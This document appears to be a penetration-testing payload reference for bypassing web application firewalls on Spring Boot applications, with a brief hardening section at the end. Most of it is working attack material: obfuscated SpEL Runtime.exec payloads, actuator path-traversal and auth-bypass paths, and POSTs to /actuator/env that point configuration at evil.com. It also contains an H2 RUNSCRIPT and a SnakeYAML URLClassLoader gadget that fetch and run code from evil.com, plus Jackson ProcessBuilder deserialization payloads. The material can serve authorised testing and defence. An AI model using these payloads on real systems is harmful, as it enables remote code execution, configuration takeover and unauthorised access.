---
id: WAF-TECH-002
title: Spring Boot WAF Bypass Payloads
category: Technology-Specific Bypasses
target_framework: Spring Boot
framework_versions: "2.x - 3.x"
severity_range: Medium-Critical
---

# Spring Boot WAF Bypass Payloads

## Framework-Specific Attack Surface

Spring Boot has unique characteristics affecting WAF bypass:
- **Actuator Endpoints** - `/actuator/*` endpoints exposed by default
- **SpEL (Spring Expression Language)** - Powerful injection vector
- **Property Injection** - `@Value`, `@ConfigurationProperties`, `application.yml`
- **Deserialization** - Jackson, SnakeYAML, Hessian
- **Path Matching** - AntPathMatcher, PathPatternParser
- **Content Negotiation** - JSON, XML, form, multipart

---

## 1. Actuator Endpoint Bypasses

### Exposed Endpoints Enumeration
```bash
# Default actuator endpoints (Spring Boot 2.x)
/actuator/env
/actuator/health
/actuator/beans
/actuator/mappings
/actuator/configprops
/actuator/threaddump
/actuator/heapdump
/actuator/loggers
/actuator/httptrace
/actuator/auditevents

# Spring Boot 3.x (different paths)
/actuator
/actuator/health
/actuator/info
/actuator/metrics
/actuator/prometheus
```

### WAF Bypass for Actuator
```bash
# Path traversal to bypass WAF rules blocking /actuator
/actuator/..;/env
/actuator/.;/env
/actuator//env
/actuator/%2e%2e/env
/actuator/..%2fenv

# Matrix variable injection (Spring MVC)
/actuator/env;id=test
/actuator/env;x=y

# Case variation
/Actuator/env
/ACTUATOR/env
/actuator/EnV
```

### Environment Property Injection
```bash
# POST to /actuator/env to inject properties
POST /actuator/env
Content-Type: application/json

{
  "name": "spring.cloud.bootstrap.location",
  "value": "http://evil.com/payload.yml"
}

# Or via Spring Cloud Config
{
  "name": "spring.config.import",
  "value": "http://evil.com/config"
}
```

---

## 2. SpEL (Spring Expression Language) Injection

### SpEL Payloads for WAF Bypass
```bash
# Basic SpEL
#{T(java.lang.Runtime).getRuntime().exec('calc')}
#{new java.lang.ProcessBuilder('calc').start()}

# Obfuscated SpEL (bypass signature-based WAF)
#{T(java.lang.Run#{''}time).getRuntime().exec('calc')}
#{T(java.lang.Runtime).getRuntime().exec(new String(new byte[]{99, 97, 108, 99}))}

# Property-based SpEL
${T(java.lang.Runtime).getRuntime().exec('calc')}
${T(java.lang.System).getProperty('user.dir')}

# In @Value or configuration
@Value("#{T(java.lang.Runtime).getRuntime().exec('id')}")
```

### SpEL in HTTP Parameters
```bash
# If application uses SpEL in request params
/search?q=#{T(java.lang.Runtime).getRuntime().exec('id')}
/search?q=${T(java.lang.Runtime).getRuntime().exec('id')}

# JSON body
{"query": "#{T(java.lang.Runtime).getRuntime().exec('id')}"}

# XML body (Spring MVC handles XML)
<search><query>#{T(java.lang.Runtime).getRuntime().exec('id')}</query></search>
```

---

## 3. Property Injection via Configuration

### Spring Cloud Config / Config Server
```bash
# If Config Server is used, test property injection
POST /actuator/env
{"name": "spring.cloud.config.uri", "value": "http://evil.com"}

# Spring Cloud Config client refresh
POST /actuator/refresh
```

### YAML Deserialization (SnakeYAML)
```yaml
# In application.yml or via property injection
spring:
  datasource:
    url: "jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://evil.com/payload.sql'"
    driver-class-name: org.h2.Driver
```

---

## 4. Deserialization Attacks

### Jackson Polymorphic Deserialization
```json
{
  "@class": "java.lang.ProcessBuilder",
  "command": ["calc"]
}

# Or with Spring's default typing
{
  "type": "java.lang.ProcessBuilder",
  "command": ["calc"]
}
```

### SnakeYAML (YAML payload)
```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://evil.com/payload.jar"]
  ]]
]
```

---

## 5. Path Matching Bypasses

### AntPathMatcher (Spring Boot 2.x default)
```bash
# AntPathMatcher patterns
/admin/**/secret -> /admin/anything/secret
/admin/*/secret -> /admin/one/secret (not /admin/one/two/secret)

# Bypass patterns
/admin/..;/secret
/admin/.;/secret
/admin//secret
/admin/%2e%2e/secret
/admin/%2e%2e%2fsecret

# Matrix variables
/admin;malicious=value/secret
```

### PathPatternParser (Spring Boot 3.x default)
```bash
# PathPatternParser is stricter but test:
/admin/{path}/secret -> /admin/anything/secret
/admin/**/secret -> /admin/anything/secret (trailing slash matters)

# Test trailing slash normalization
/admin/secret/
/admin//secret//
```

---

## 6. Content Negotiation Bypasses

### JSON/XML/Form Multipart
```bash
# Spring MVC handles multiple content types
# Test same payload in different formats

# JSON
POST /api/users
Content-Type: application/json
{"name": "#{T(java.lang.Runtime).getRuntime().exec('id')}"}

# XML
POST /api/users
Content-Type: application/xml
<user><name>#{T(java.lang.Runtime).getRuntime().exec('id')}</name></user>

# Form
POST /api/users
Content-Type: application/x-www-form-urlencoded
name=#{T(java.lang.Runtime).getRuntime().exec('id')}

# Multipart
POST /api/users
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary
------WebKitFormBoundary
Content-Disposition: form-data; name="name"

#{T(java.lang.Runtime).getRuntime().exec('id')}
------WebKitFormBoundary--
```

### HTTP Method Override
```bash
# Spring supports _method parameter
POST /api/users?_method=DELETE
POST /api/users?_method=PATCH

# Header override
X-HTTP-Method-Override: DELETE
X-HTTP-Method: DELETE
X-Method-Override: DELETE
```

---

## 7. Spring Security Bypasses

### CSRF Bypass
```bash
# Spring Security CSRF token in header
X-CSRF-TOKEN: <token>

# Test without token
# Test with invalid token
# Test with token from different session

# Spring Security 5.8+ uses SynchronizerTokenPattern
# Test double submit cookie pattern
```

### CORS Bypass
```bash
# Spring WebMvcConfigurer CORS
Origin: https://evil.com
Access-Control-Request-Method: POST
Access-Control-Request-Headers: X-CSRF-TOKEN

# Test preflight bypass
OPTIONS /api/users
Origin: https://evil.com
Access-Control-Request-Method: POST
```

---

## 8. WAF-Specific Spring Boot Bypasses

### Cloudflare
```bash
# Cloudflare may cache actuator endpoints
# Test cache poisoning via /actuator/env
# Use chunked encoding for SpEL payloads
```

### AWS WAF
```bash
# AWS WAF inspects body - use JSON encoding
# Test SpEL in different content types
```

### ModSecurity (CRS)
```bash
# Rule 941100 (XSS) - test SpEL encoding
# Rule 942430 (SQLi) - test H2 console if enabled
# Rule 933160 (PHP) - not relevant but test RCE rules

# CRS paranoia level 1-4 testing
```

### F5 BIG-IP
```bash
# F5 ASM - test Spring Boot specific signatures
# Path traversal on actuator
```

---

## 9. Verification Checklist

| Test | Payload | Expected Bypass |
|------|---------|-----------------|
| Actuator Enum | `/actuator/..;/env` | Info disclosure |
| SpEL RCE | `#{T(java.lang.Runtime).getRuntime().exec('id')}` | Command execution |
| Property Inject | POST `/actuator/env` with malicious config | Config takeover |
| Deserialization | Jackson `@class` payload | RCE |
| Path Matching | `/admin/..;/secret` | Auth bypass |
| Content Negotiation | SpEL in XML body | WAF misses XML |
| Method Override | `_method=DELETE` | Verb bypass |
| Actuator Refresh | POST `/actuator/refresh` | Config reload |

---

## 10. Configuration Hardening (Defense)

```yaml
# application.yml
management:
  endpoints:
    web:
      exposure:
        include: health,info  # Only expose minimal
      base-path: /manage      # Change from /actuator
  endpoint:
    env:
      enabled: false
    refresh:
      enabled: false

spring:
  main:
    allow-bean-definition-overriding: false
  mvc:
    pathmatch:
      matching-strategy: ant_path_matcher  # Explicit

# Disable default typing in Jackson
spring:
  jackson:
    default-typing:  # Remove or set to NON_FINAL

# Security headers
server:
  servlet:
    session:
      cookie:
        secure: true
        http-only: true
        same-site: strict
```
